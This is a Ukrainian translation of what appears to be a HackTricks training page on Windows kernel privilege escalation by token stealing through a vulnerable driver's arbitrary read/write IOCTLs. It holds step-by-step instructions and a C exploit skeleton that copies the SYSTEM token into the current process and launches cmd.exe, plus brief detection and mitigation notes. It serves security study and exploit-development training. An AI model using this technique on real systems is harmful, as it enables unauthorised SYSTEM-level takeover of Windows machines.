# <span class="translation-source-anchor" id="windows-kernel-eop-token-stealing-з-довільним-kernel-rw"></span><span class="translation-source-anchor" id="windows-kernel-eop-token-stealing-with-arbitrary-kernel-rw"></span>Windows kernel EoP: викрадення токена за допомогою довільного читання/запису в ядрі

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Огляд

Якщо вразливий драйвер надає IOCTL, що дає зловмиснику примітиви довільного читання та/або запису в ядрі, підвищити привілеї до NT AUTHORITY\SYSTEM часто можна, викравши маркер доступу SYSTEM. Цей метод копіює вказівник Token із EPROCESS процесу SYSTEM до EPROCESS поточного процесу.<sup>[[2]](#references)</sup>

Чому це працює:
- Кожен процес має структуру EPROCESS, яка містить (серед інших полів) Token (насправді EX_FAST_REF на об’єкт маркера).
- Процес SYSTEM (PID 4) має маркер з увімкненими всіма привілеями.
- Заміна вказівника EPROCESS.Token поточного процесу на вказівник маркера SYSTEM негайно запускає поточний процес від імені SYSTEM.<sup>[[1]](#references)</sup>

> Зміщення в EPROCESS різняться залежно від версії Windows. Визначайте їх динамічно (за символами) або використовуйте константи, що відповідають конкретній версії. Також пам’ятайте, що EPROCESS.Token — це EX_FAST_REF (молодші 3 біти є прапорцями лічильника посилань).

## <span class="translation-source-anchor" id="загальні-етапи"></span><span class="translation-source-anchor" id="high-level-steps"></span>Етапи високого рівня

1) Знайдіть базову адресу ntoskrnl.exe та визначте адресу PsInitialSystemProcess.
   - У режимі користувача скористайтеся NtQuerySystemInformation(SystemModuleInformation) або EnumDeviceDrivers, щоб отримати базові адреси завантажених драйверів.
   - Додайте зміщення PsInitialSystemProcess (отримане із символів або реверс-інжинірингу) до базової адреси ядра, щоб отримати його адресу.
2) Прочитайте вказівник за адресою PsInitialSystemProcess → це вказівник ядра на EPROCESS процесу SYSTEM.
3) З EPROCESS процесу SYSTEM прочитайте зміщення UniqueProcessId і ActiveProcessLinks, щоб пройти двозв’язаний список структур EPROCESS (ActiveProcessLinks.Flink/Blink), доки не знайдете EPROCESS, у якому UniqueProcessId дорівнює GetCurrentProcessId(). Збережіть обидва значення:
   - EPROCESS_SYSTEM (для SYSTEM)
   - EPROCESS_SELF (для поточного процесу)
4) Прочитайте значення маркера SYSTEM: Token_SYS = *(EPROCESS_SYSTEM + TokenOffset).
   - Очистьте молодші 3 біти: Token_SYS_masked = Token_SYS & ~0xF (зазвичай ~0xF або ~0x7, залежно від збірки; у x64 використовуються молодші 3 біти — маска 0xFFFFFFFFFFFFFFF8).
5) Варіант A (поширений): збережіть молодші 3 біти вашого поточного маркера й додайте їх до вказівника SYSTEM, щоб зберегти узгодженість вбудованого лічильника посилань.
   - Token_ME = *(EPROCESS_SELF + TokenOffset)
   - Token_NEW = (Token_SYS_masked | (Token_ME & 0x7))
6) Запишіть Token_NEW назад за адресою (EPROCESS_SELF + TokenOffset), використовуючи примітив запису в ядро.
7) Тепер ваш поточний процес працює від імені SYSTEM. За бажанням запустіть новий cmd.exe або powershell.exe для підтвердження.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="pseudocode"></span>Псевдокод

Нижче наведено каркас, який використовує лише два IOCTL вразливого драйвера: один для читання 8 байтів із ядра, інший — для запису 8 байтів у ядро. Замініть їх на інтерфейс свого драйвера.<sup>[[1]](#references)</sup>

```c
#include <Windows.h>
#include <Psapi.h>
#include <stdint.h>

// Device + IOCTLs are driver-specific
#define DEV_PATH   "\\\\.\\VulnDrv"
#define IOCTL_KREAD  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KWRITE CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Version-specific (examples only – resolve per build!)
static const uint32_t Off_EPROCESS_UniquePid    = 0x448; // varies
static const uint32_t Off_EPROCESS_Token        = 0x4b8; // varies
static const uint32_t Off_EPROCESS_ActiveLinks  = 0x448 + 0x8; // often UniquePid+8, varies

BOOL kread_qword(HANDLE h, uint64_t kaddr, uint64_t *out) {
    struct { uint64_t addr; } in; struct { uint64_t val; } outb; DWORD ret;
    in.addr = kaddr; return DeviceIoControl(h, IOCTL_KREAD, &in, sizeof(in), &outb, sizeof(outb), &ret, NULL) && (*out = outb.val, TRUE);
}
BOOL kwrite_qword(HANDLE h, uint64_t kaddr, uint64_t val) {
    struct { uint64_t addr, val; } in; DWORD ret;
    in.addr = kaddr; in.val = val; return DeviceIoControl(h, IOCTL_KWRITE, &in, sizeof(in), NULL, 0, &ret, NULL);
}

// Get ntoskrnl base (one option)
uint64_t get_nt_base(void) {
    LPVOID drivers[1024]; DWORD cbNeeded;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded) && cbNeeded >= sizeof(LPVOID)) {
        return (uint64_t)drivers[0]; // first is typically ntoskrnl
    }
    return 0;
}

int main(void) {
    HANDLE h = CreateFileA(DEV_PATH, GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 1;

    // 1) Resolve PsInitialSystemProcess
    uint64_t nt = get_nt_base();
    uint64_t PsInitialSystemProcess = nt + /*offset of symbol*/ 0xDEADBEEF; // resolve per build

    // 2) Read SYSTEM EPROCESS
    uint64_t EPROC_SYS; kread_qword(h, PsInitialSystemProcess, &EPROC_SYS);

    // 3) Walk ActiveProcessLinks to find current EPROCESS
    DWORD myPid = GetCurrentProcessId();
    uint64_t cur = EPROC_SYS; // list is circular
    uint64_t EPROC_ME = 0;
    do {
        uint64_t pid; kread_qword(h, cur + Off_EPROCESS_UniquePid, &pid);
        if ((DWORD)pid == myPid) { EPROC_ME = cur; break; }
        uint64_t flink; kread_qword(h, cur + Off_EPROCESS_ActiveLinks, &flink);
        cur = flink - Off_EPROCESS_ActiveLinks; // CONTAINING_RECORD
    } while (cur != EPROC_SYS);

    // 4) Read tokens
    uint64_t tok_sys, tok_me;
    kread_qword(h, EPROC_SYS + Off_EPROCESS_Token, &tok_sys);
    kread_qword(h, EPROC_ME  + Off_EPROCESS_Token, &tok_me);

    // 5) Mask EX_FAST_REF low bits and splice refcount bits
    uint64_t tok_sys_mask = tok_sys & ~0xF; // or ~0x7 on some builds
    uint64_t tok_new = tok_sys_mask | (tok_me & 0x7);

    // 6) Write back
    kwrite_qword(h, EPROC_ME + Off_EPROCESS_Token, tok_new);

    // 7) We are SYSTEM now
    system("cmd.exe");
    return 0;
}
```

Нотатки:
- Зміщення: Використовуйте `dt nt!_EPROCESS` у WinDbg із PDB-файлами цільової системи або завантажувач символів під час виконання, щоб отримати правильні зміщення. Не задавайте їх навмання жорстко.
- Маска: На x64 токен є EX_FAST_REF; молодші 3 біти — це біти лічильника посилань. Збереження початкових молодших бітів вашого токена допоможе уникнути негайних невідповідностей лічильника посилань.
- Стабільність: Надавайте перевагу підвищенню привілеїв поточного процесу; якщо підвищити привілеї короткоживучого допоміжного процесу, після його завершення ви можете втратити SYSTEM.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="виявлення-та-помякшення"></span><span class="translation-source-anchor" id="detection--mitigation"></span>Виявлення та пом’якшення наслідків
- Першопричиною є завантаження непідписаних або ненадійних сторонніх драйверів, які надають доступ до потужних IOCTL.
- Блок-лист драйверів ядра (HVCI/CI), DeviceGuard і правила Attack Surface Reduction можуть запобігти завантаженню вразливих драйверів.
- EDR може відстежувати підозрілі послідовності IOCTL, що реалізують довільне читання/запис, а також підміну токенів.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [HTB Reaper: витік через форматний рядок + стековий BOF → ROP із VirtualAlloc (RCE) і крадіжка токена ядра](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [2] [FuzzySecurity – Windows Kernel ExploitDev (приклади викрадення токенів)](https://www.fuzzysecurity.com/tutorials/expDev/17.html)

{{#include ../../banners/hacktricks-training.md}}
